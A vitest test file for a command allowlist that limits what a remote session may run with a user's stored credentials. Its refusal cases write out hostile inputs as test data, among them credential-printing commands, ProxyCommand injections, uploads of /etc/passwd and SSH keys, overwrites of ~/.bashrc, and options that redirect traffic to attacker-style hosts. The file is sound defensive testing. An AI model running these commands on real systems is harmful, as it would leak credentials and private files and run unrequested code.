/**
 * A session on another machine asks only for a program on the list,
 * named bare, and only for what the list lets by of it: nothing that
 * hands a credential of Joel's back, changes how a program is set up
 * at home or runs a program the command doesn't show, and no word
 * naming a path outside the ask's own folder.
 */

import { describe, expect, it } from "vitest";
import { notAsked } from "../../../../lib/internal/secrets/room-ask-programs.ts";

const HANDS_BACK = "would hand a credential of Joel's back to the room";
const SETS_UP = "would change how the program is set up at home";
const RUNS = "would run a program at home that the command doesn't show";
const SENDS =
	"would send what the program keeps of Joel's to a place the room names";
const APART =
	"a word after an option is read both as its value and as the program's next word, so a value is written against its option (--namespace=x)";

describe("a program a room asks to run with a secret", () => {
	it.each([
		[["curl", "-H", "Authorization: Bearer $TOKEN", "https://example.com/v1"]],
		[["wget", "-O", "-", "https://example.com/list"]],
		[["xh", "get", "https://example.com/list"]],
		[["http", "example.com/list"]],
		[["gh", "api", "repos/o/r/issues", "--jq", ".[].title"]],
		[["gh", "release", "upload", "v1", "dist.tgz", "-R", "o/r"]],
		[["gh", "pr", "list", "-R", "o/r"]],
		[["gh", "secret", "set", "NAME", "--body", "$SECRET", "-R", "o/r"]],
		[["gcloud", "auth", "list"]],
		[["gcloud", "config", "list"]],
		[["gcloud", "beta", "compute", "instances", "list", "--project=x"]],
		[["gcloud", "compute", "ssh", "vm", "--command=uptime"]],
		[["gcloud", "--quiet", "compute", "instances", "list"]],
		[["gcloud", "beta", "auth", "list"]],
		[["kubectl", "apply", "--server-side", "--filename=https://x.example/y"]],
		[["kubectl", "get", "pods", "--namespace=x", "--output=json"]],
		[["kubectl", "logs", "-f", "pod"]],
		[["helm", "list", "--kube-context=x"]],
		[["gh", "pr", "view", "1", "--json=title"]],
		[["gh", "api", "repos/o/r", "-f", "name=x", "-f", "title=y"]],
		[["gsutil", "-m", "cp", "gs://a/x", "gs://b/x"]],
		[["bq", "ls", "--format=json"]],
		[["curl", "-sSfL", "https://example.com/v1"]],
		[["http", "--print=b", "example.com/list"]],
		// A word held back as a program's first is any word after it.
		[["gcloud", "compute", "instances", "describe", "components"]],
		[["gcloud", "config", "get", "set"]],
		[["gsutil", "ls", "gs://bucket/x"]],
		[["bq", "ls"]],
		[["kubectl", "get", "pods", "-A"]],
		[["kubectl", "config", "view"]],
		[["kubectl", "config", "current-context"]],
		[["kubectl", "apply", "-f", "https://example.com/x.yaml"]],
		[["helm", "list", "-A"]],
		[["helm", "repo", "list"]],
		[["helm", "upgrade", "x", "oci://ghcr.io/o/chart", "--set=a=b"]],
		[["docker", "pull", "ghcr.io/o/r:tag"]],
		[["docker", "--context=x", "image", "inspect", "y"]],
		[["skopeo", "inspect", "docker://ghcr.io/o/r"]],
		[["crane", "digest", "ghcr.io/o/r"]],
	])("is one on the list, as %j is", (call) => {
		expect(notAsked(call)).toBeUndefined();
	});

	it.each([
		[["npm", "publish"], "npm"],
		[["cargo", "publish"], "cargo"],
		[["git", "ls-remote", "https://example.com/o/r"], "git"],
		[["python3", "-c", "print(1)"], "python3"],
		[["env", "X=1", "curl", "https://example.com"], "env"],
		[["timeout", "9", "curl", "https://example.com"], "timeout"],
		[["terraform", "plan"], "terraform"],
		[["tmux", "new", "curl https://example.com"], "tmux"],
		[["sh", "-c", "curl https://example.com | sort"], "sh"],
		[["constructor", "x"], "constructor"],
	])("is refused by name where %j runs one on no list", (call, program) => {
		expect(notAsked(call)).toEqual({
			why: `its command runs ${program}, which isn't among the programs a room may ask to run with a secret (curl, wget, xh, http, https, gh, gcloud, gsutil, bq, kubectl, helm, crane, skopeo, docker, podman, nerdctl, buildah); one is added by a line in lib/internal/secrets/room-ask-programs.ts`,
			unlisted: program,
		});
	});

	it.each([
		[["a b", "x"]],
		[["-c", "x"]],
		[["__proto__", "x"]],
		[[`${"n".repeat(65)}`]],
		[[]],
	])("is counted under no name where %j names none as a program is", (call) => {
		const not = notAsked(call);

		expect(not?.why).toContain("which isn't among the programs a room may ask");
		expect(not).not.toHaveProperty("unlisted");
	});

	it("says no more of a long word of the room's than its start", () => {
		expect(notAsked([`${"n".repeat(200)} publish`])?.why).toContain(
			`its command runs ${"n".repeat(60)}…, which`,
		);
	});

	it.each([
		[["/usr/bin/curl", "https://example.com"]],
		[["./curl", "https://example.com"]],
		[["bin/gh", "api", "user"]],
	])("is refused where %j names it by a path", (call) => {
		const not = notAsked(call);

		expect(not?.why).toBe(
			`its command names its program by a path (${call[0]}), and a room may ask for one only by its name, one of curl, wget, xh, http, https, gh, gcloud, gsutil, bq, kubectl, helm, crane, skopeo, docker, podman, nerdctl, buildah`,
		);
		expect(not).not.toHaveProperty("unlisted");
	});
});

describe("what a room asks of a listed program", () => {
	it.each([
		[["gh", "auth", "token"], "gh", "auth"],
		[["gh", "alias", "set", "x", "!id"], "gh", "alias"],
		[["gh", "extension", "exec", "x"], "gh", "extension"],
		[["gh", "repo", "clone", "o/r", "--", "-c", "core.pager=x"], "gh", "repo"],
		[["gh", "codespace", "ssh"], "gh", "codespace"],
		[["gh", "x"], "gh", "x"],
		// An option's value written before the verb stands as the verb.
		[["gh", "-R", "o/r", "pr", "checkout", "1"], "gh", "o/r"],
		[["kubectl", "edit", "deploy/x"], "kubectl", "edit"],
		[["kubectl", "whoami"], "kubectl", "whoami"],
		[["kubectl", "proxy"], "kubectl", "proxy"],
		[["kubectl", "plugin", "list"], "kubectl", "plugin"],
		[["helm", "diff", "upgrade", "x", "y"], "helm", "diff"],
		[["helm", "plugin", "install", "x"], "helm", "plugin"],
		[["helm", "registry", "login", "ghcr.io"], "helm", "registry"],
		[["docker", "login", "ghcr.io"], "docker", "login"],
		[["docker", "run", "alpine", "id"], "docker", "run"],
		[["podman", "logout"], "podman", "logout"],
		[["nerdctl", "exec", "x", "id"], "nerdctl", "exec"],
		[["buildah", "bud", "."], "buildah", "bud"],
	])(
		"is refused where %j has %s run %s, a first word not its own",
		(call, program, verb) => {
			expect(notAsked(call)?.why).toContain(
				`its command has ${program} run ${verb}, which isn't among what a room may ask of ${program} (`,
			);
		},
	);

	it.each([[["gh"]], [["kubectl", "--context=x"]], [["helm", "-A"]]])(
		"is refused where %j gives a program held to its own words none",
		(call) => {
			expect(notAsked(call)?.why).toContain("run with no word after it");
		},
	);

	it.each([
		[["gcloud", "auth", "print-access-token"], "gcloud auth", "list"],
		[["gcloud", "beta", "auth", "print-identity-token"], "gcloud auth", "list"],
		[
			["gcloud", "auth", "application-default", "print-access-token"],
			"gcloud auth",
			"list",
		],
		[["gcloud", "auth", "--format=json"], "gcloud auth", "list"],
	])(
		"is refused where %j may hand Joel's credential back",
		(call, begins, only) => {
			expect(notAsked(call)?.why).toContain(`its command has ${begins} run `);
			expect(notAsked(call)?.why).toContain(
				`where only ${only} may be asked of it, and any other ${HANDS_BACK}`,
			);
		},
	);

	it.each([
		[
			["gcloud", "config", "config-helper", "--format=json"],
			"gcloud config run config-helper",
			HANDS_BACK,
		],
		[["crane", "auth", "token", "ghcr.io"], "crane run auth", HANDS_BACK],
		[["crane", "auth", "get", "ghcr.io"], "crane run auth", HANDS_BACK],
		[
			["gcloud", "config", "set", "project", "x"],
			"gcloud config run set",
			SETS_UP,
		],
		[
			["gcloud", "config", "unset", "project"],
			"gcloud config run unset",
			SETS_UP,
		],
		[
			["gcloud", "config", "configurations", "activate", "x"],
			"gcloud config run configurations",
			SETS_UP,
		],
		[
			["gcloud", "container", "clusters", "get-credentials", "c"],
			"gcloud run get-credentials",
			SETS_UP,
		],
		// The round on #2758, C and D: held only where one command took them.
		[
			["gcloud", "container", "fleet", "memberships", "get-credentials", "m"],
			"gcloud run get-credentials",
			SETS_UP,
		],
		[
			["gcloud", "container", "aws", "clusters", "get-credentials", "c"],
			"gcloud run get-credentials",
			SETS_UP,
		],
		[["gcloud", "compute", "config-ssh"], "gcloud run config-ssh", SETS_UP],
		[
			["gcloud", "container", "--project", "x", "clusters", "get-credentials"],
			"gcloud run get-credentials",
			SETS_UP,
		],
		[
			["gh", "issue", "develop", "1", "--checkout"],
			"gh issue run develop",
			RUNS,
		],
		[
			["kubectl", "apply", "edit-last-applied", "deploy/x"],
			"kubectl run edit-last-applied",
			RUNS,
		],
		[
			["gcloud", "components", "install", "x"],
			"gcloud run components",
			SETS_UP,
		],
		[["gcloud", "init"], "gcloud run init", SETS_UP],
		[["gsutil", "config"], "gsutil run config", SETS_UP],
		[["bq", "init"], "bq run init", SETS_UP],
		[["skopeo", "login", "ghcr.io"], "skopeo run login", SETS_UP],
		[["skopeo", "logout", "ghcr.io"], "skopeo run logout", SETS_UP],
		[["gh", "pr", "checkout", "1"], "gh pr run checkout", RUNS],
		[["gh", "pr", "-R", "o/r", "checkout", "1"], "gh pr run checkout", RUNS],
		[["gh", "pr", "create", "--fill"], "gh pr run create", RUNS],
		[["gh", "pr", "new"], "gh pr run new", RUNS],
	])(
		"is refused where %j has a verb the list holds back",
		(call, runs, why) => {
			expect(notAsked(call)?.why).toBe(`its command has ${runs}, which ${why}`);
		},
	);

	it.each([
		[
			["kubectl", "config", "use-context", "x"],
			"kubectl config",
			"use-context",
		],
		[
			["kubectl", "config", "set-credentials", "x"],
			"kubectl config",
			"set-credentials",
		],
		[["kubectl", "config"], "kubectl config", "with no word after it"],
		[["helm", "repo", "add", "x", "https://example.com"], "helm repo", "add"],
		[["helm", "repo", "update"], "helm repo", "update"],
		[["docker", "image", "rm", "x"], "docker image", "rm"],
	])(
		"is refused where %j follows a word with one not let by",
		(call, begins, next) => {
			expect(notAsked(call)?.why).toContain(
				`its command has ${begins} run ${next}, where only `,
			);
		},
	);

	it.each([
		[
			["kubectl", "config", "view", "--raw"],
			"kubectl config --raw",
			HANDS_BACK,
		],
		[
			["kubectl", "config", "view", "--minify", "--raw=true"],
			"kubectl config --raw",
			HANDS_BACK,
		],
		[
			["helm", "template", "x", "--post-renderer=./x"],
			"helm --post-renderer",
			RUNS,
		],
		[
			["helm", "install", "x", "y", "--post-renderer-args=a"],
			"helm --post-renderer-args",
			RUNS,
		],
		[
			["gcloud", "compute", "ssh", "vm", "--ssh-flag=-oProxyCommand=x"],
			"gcloud --ssh-flag",
			RUNS,
		],
		[
			["gcloud", "compute", "scp", "--scp-flag=-oProxyCommand=x", "a", "vm:b"],
			"gcloud --scp-flag",
			RUNS,
		],
		[
			["gcloud", "cloud-shell", "ssh", "--ssh-flag=-oProxyCommand=x"],
			"gcloud --ssh-flag",
			RUNS,
		],
		[
			["gcloud", "projects", "list", "--log-http"],
			"gcloud --log-http",
			HANDS_BACK,
		],
		// The round on #2758, B: each hands back, or sends away, what
		// the program keeps of Joel's.
		[
			["kubectl", "config", "view", "--flatten"],
			"kubectl config --flatten",
			HANDS_BACK,
		],
		[["bq", "--apilog=-", "ls"], "bq --apilog", HANDS_BACK],
		[["bq", "--api=https://x.example", "ls"], "bq --api", SENDS],
		[
			["docker", "--host=tcp://x.example:2375", "pull", "y"],
			"docker --host",
			SENDS,
		],
		[["podman", "--url=tcp://x.example", "pull", "y"], "podman --url", SENDS],
		[
			["kubectl", "get", "pods", "--server=https://x.example"],
			"kubectl --server",
			SENDS,
		],
		[
			["helm", "list", "--kube-apiserver=https://x.example"],
			"helm --kube-apiserver",
			SENDS,
		],
		[
			["curl", "--netrc", "-v", "https://example.com"],
			"curl --netrc",
			HANDS_BACK,
		],
		[
			["curl", "--netrc-file=x", "https://example.com"],
			"curl --netrc-file",
			HANDS_BACK,
		],
		[["http", "--session=x", "example.com"], "http --session", HANDS_BACK],
		[
			["xh", "--session-read-only=x", "example.com"],
			"xh --session-read-only",
			HANDS_BACK,
		],
		[["gh", "pr", "view", "1", "--web"], "gh --web", RUNS],
		[
			["kubectl", "create", "--filename=x.yaml", "--edit"],
			"kubectl --edit",
			RUNS,
		],
		// A name cut short is the name, to a program that takes it so.
		[["bq", "--apil=-", "ls"], "bq --apil", HANDS_BACK],
	])(
		"is refused where %j gives an option the list holds back",
		(call, gives, why) => {
			expect(notAsked(call)?.why).toBe(
				`its command gives ${gives}, which ${why}`,
			);
		},
	);

	it.each([
		[["gcloud", "compute", "ssh", "vm", "--", "-o", "ProxyCommand=x"]],
		[
			[
				"gcloud",
				"compute",
				"tpus",
				"tpu-vm",
				"ssh",
				"x",
				"--",
				"-oProxyCommand=x",
			],
		],
	])("is refused where %j gives gcloud words past --", (call) => {
		expect(notAsked(call)?.why).toBe(
			`its command gives gcloud words past --, which ${RUNS}`,
		);
	});

	// The round on #2758, B: which letters after a dash a program takes
	// for options is its own to say, so the letter is refused anywhere
	// among them.
	it.each([
		[
			["curl", "-n", "-v", "https://example.com"],
			"curl",
			"n",
			"-n",
			HANDS_BACK,
		],
		[["curl", "-svn", "https://example.com"], "curl", "n", "-svn", HANDS_BACK],
		[["gsutil", "-D", "ls", "gs://b"], "gsutil", "D", "-D", HANDS_BACK],
		[["gsutil", "-DD", "ls", "gs://b"], "gsutil", "D", "-DD", HANDS_BACK],
		[
			["gsutil", "-oCredentials:gs_host=x.example", "ls"],
			"gsutil",
			"o",
			"-oCredentials:gs_host=x.example",
			SENDS,
		],
		[
			["docker", "-Htcp://x.example", "pull", "y"],
			"docker",
			"H",
			"-Htcp://x.example",
			SENDS,
		],
		[
			["kubectl", "get", "pods", "-shttps://x.example"],
			"kubectl",
			"s",
			"-shttps://x.example",
			SENDS,
		],
		[["gh", "issue", "view", "1", "-w"], "gh", "w", "-w", RUNS],
		// What it costs: a value written against its letter that holds one.
		[["kubectl", "get", "pods", "-ojson"], "kubectl", "s", "-ojson", SENDS],
	])(
		"is refused where %j gives %s a word that may be read as -%s",
		(call, program, letter, word, why) => {
			expect(notAsked(call)?.why).toContain(
				`its command gives ${program} a word that may be read as -${letter} (${word}), which ${why}; another option is written by its long name, or apart from its value`,
			);
		},
	);

	// HBZALA's finding on #2758, and the round's F7: an option written
	// apart from its value moved the verb out from under its rule.
	it.each([
		[
			["gcloud", "--project", "x", "auth", "print-access-token"],
			"gcloud auth run print-access-token",
		],
		[
			["gcloud", "--account", "x", "config", "config-helper", "--format=json"],
			"gcloud config run config-helper",
		],
		[
			["gcloud", "config", "--project", "x", "config-helper"],
			"gcloud config run config-helper",
		],
		[
			["kubectl", "-n", "get", "config", "view", "--raw"],
			"gives kubectl config --raw",
		],
		[
			[
				"kubectl",
				"-n",
				"get",
				"config",
				"set-credentials",
				"u",
				"--exec-command=x",
			],
			"kubectl config run set-credentials",
		],
		[["kubectl", "-n", "get", "proxy"], "kubectl run proxy"],
		[
			["helm", "-n", "list", "repo", "add", "x", "https://h.example"],
			"helm repo run add",
		],
		[
			["helm", "-n", "list", "plugin", "install", "https://h.example/p"],
			"helm run plugin",
		],
		[
			["gh", "--hostname", "api", "auth", "token", "--hostname=github.com"],
			"gh run auth",
		],
		[["docker", "--context", "pull", "run", "alpine", "id"], "docker run run"],
	])(
		"is refused where %j may be read as a call the list holds back",
		(call, says) => {
			const why = notAsked(call)?.why;

			expect(why).toContain(says);
			expect(why).toContain(APART);
		},
	);

	it("is refused where more options stand apart from their values than are read", () => {
		const apart = Array.from({ length: 80 }, () => ["-a", "v"]).flat();

		expect(notAsked(["gcloud", ...apart, "auth", "list"])?.why).toBe(
			`its command writes more options apart from their values than are read; ${APART}`,
		);
	});
});

describe("a path a room's command names", () => {
	it.each([
		[["curl", "-d", "@/etc/passwd", "https://example.com"], "@/etc/passwd"],
		[["curl", "file:///etc/passwd"], "file:///etc/passwd"],
		[["curl", "FILE:///etc/passwd"], "FILE:///etc/passwd"],
		[
			["curl", "-o", "/home/joel/.bashrc", "https://example.com"],
			"/home/joel/.bashrc",
		],
		[
			["curl", "-o/home/joel/.bashrc", "https://example.com"],
			"-o/home/joel/.bashrc",
		],
		[["curl", "-sSo~/.bashrc", "https://example.com"], "-sSo~/.bashrc"],
		// The round on #2758, A: only letters were read as short options.
		[
			["curl", "-4o/home/joel/.bashrc", "https://example.com"],
			"-4o/home/joel/.bashrc",
		],
		[["curl", "-#o~/.bashrc", "https://example.com"], "-#o~/.bashrc"],
		[["wget", "-4O../x", "https://example.com"], "-4O../x"],
		[["curl", "-o", "~/.bashrc", "https://example.com"], "~/.bashrc"],
		[
			["curl", "--output=~joel/.bashrc", "https://example.com"],
			"--output=~joel/.bashrc",
		],
		[["wget", "-P", "~", "https://example.com"], "~"],
		[["curl", "-o", "../x", "https://example.com"], "../x"],
		[["curl", "-o", "a/../../x", "https://example.com"], "a/../../x"],
		[["curl", "-o..", "https://example.com"], "-o.."],
		[
			["curl", "--unix-socket", "/var/run/docker.sock", "http://x/"],
			"/var/run/docker.sock",
		],
		[["curl", "-o", "/dev/null/x", "https://example.com"], "/dev/null/x"],
		[["curl", "-o", "/dev/nullx", "https://example.com"], "/dev/nullx"],
		[["gh", "api", "/repos/o/r"], "/repos/o/r"],
		[
			["gh", "api", "repos/o/r", "-F", "body=@/etc/passwd"],
			"body=@/etc/passwd",
		],
		[
			["gh", "release", "upload", "v1", "/home/joel/.ssh/id_ed25519"],
			"/home/joel/.ssh/id_ed25519",
		],
		[["gsutil", "cp", "/home/joel/x", "gs://bucket/"], "/home/joel/x"],
		[["kubectl", "apply", "-f", "/home/joel/x.yaml"], "/home/joel/x.yaml"],
		[
			["skopeo", "copy", "dir:/home/joel/x", "docker://r/x"],
			"dir:/home/joel/x",
		],
		[["kubectl", "cp", "pod:/var/log/x", "x"], "pod:/var/log/x"],
		[
			["helm", "install", "x", "y", "--set-file=key=/etc/passwd"],
			"--set-file=key=/etc/passwd",
		],
	])(
		"is refused where %j names one outside the ask's own folder",
		(call, word) => {
			expect(notAsked(call)?.why).toBe(
				`its command names a path outside its own folder (${word}), and a room has no files at home; an address's path is written with no / before it (gh api repos/o/r)`,
			);
		},
	);

	it.each([
		[["curl", "-o", "/dev/null", "https://example.com"]],
		[
			[
				"curl",
				"--output=/dev/null",
				"-d",
				"@/dev/stdin",
				"https://example.com",
			],
		],
		[["curl", "-o/dev/null", "https://example.com"]],
		[["curl", "-4o/dev/null", "https://example.com"]],
		[["curl", "-o", "out.json", "https://example.com/a/b?c=d"]],
		[["curl", "-d", "@body.json", "https://user@example.com:8443/x"]],
		[["curl", "-H", "Accept: */*", "https://example.com"]],
		[["curl", 'https://example.com/q?query=up{job=~"x"}']],
		[["gh", "issue", "create", "--title", "the profile: x", "-R", "o/r"]],
		[["gh", "api", "repos/o/r", "--jq", ".[] | select(.a == 1) | .b"]],
		[["docker", "pull", "ghcr.io/o/r:1.2"]],
		[["kubectl", "get", "pods", "-o", "jsonpath={.items[0].metadata.name}"]],
		[["gsutil", "cp", "x.tgz", "gs://bucket/dir/x.tgz"]],
	])("is let by where %j names none", (call) => {
		expect(notAsked(call)).toBeUndefined();
	});
});
